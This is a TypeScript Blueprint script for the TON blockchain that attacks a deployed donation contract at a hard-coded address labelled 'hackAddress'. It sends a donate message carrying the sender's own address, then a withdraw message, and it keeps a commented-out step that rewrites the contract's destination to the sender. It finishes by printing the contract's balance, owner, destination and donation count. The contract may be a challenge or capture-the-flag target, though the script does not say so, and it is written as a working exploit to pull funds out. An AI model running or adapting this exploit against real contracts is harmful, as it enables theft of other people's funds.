import '@ton/test-utils';
import { Address, beginCell, Contract, ContractProvider, crc32c, fromNano, toNano, TupleBuilder } from '@ton/core';
import { NetworkProvider } from '@ton/blueprint';
import { crc32 } from 'node:zlib';

export async function run(provider: NetworkProvider) {
    const sender = provider.sender();
    if (!sender.address) throw new Error('Sender address is required');

    const hackAddress = Address.parse('EQAgNZJDPVDowvQGv8aiw-EMH8U_-IJdGDf8V6B1JzEcId2l');

    // const destination = sender.address;
    // const changeDestination = beginCell().storeUint(crc32('op::change_destination'), 32).storeAddress(destination).endCell();
    // await sender.send({ value: toNano('0.01'), to: hackAddress, body: changeDestination });


    const donate = beginCell().storeUint(crc32('op::donate'), 32).storeAddress(sender.address).endCell();
    await sender.send({ value: toNano('1.02'), to: hackAddress, body: donate });

    const withdraw = beginCell().storeUint(crc32('op::withdraw'), 32).endCell();
    await sender.send({ value: toNano('0.01'), to: hackAddress, body: withdraw });

    const hackContract = provider.open(HackContract.fromAddress(hackAddress));

    console.log('donation_goal', fromNano("1000000000"));
    console.log('gas_consumption', fromNano("5000000"));

    console.log('balance', fromNano(await hackContract.getBalance()));
    console.log('owner', await hackContract.getOwner().then(it => it.toString()));
    console.log('destination', await hackContract.getDestination().then(it => it.toString()));
    console.log('donation count', await hackContract.getDonationCount());
}

export class HackContract implements Contract {
    static fromAddress(address: Address) {
        return new HackContract(address);
    }

    readonly address: Address;

    private constructor(address: Address) {
        this.address = address;
    }

    async getBalance(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('balance', builder.build())).stack;
        return source.readBigNumber();
    }

    async getOwner(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('_owner', builder.build())).stack;
        return source.readAddress();
    }

    async getDestination(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('_destination', builder.build())).stack;
        return source.readAddress();
    }

    async getDonationCount(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('_donations_count', builder.build())).stack;
        return source.readBigNumber();
    }
}
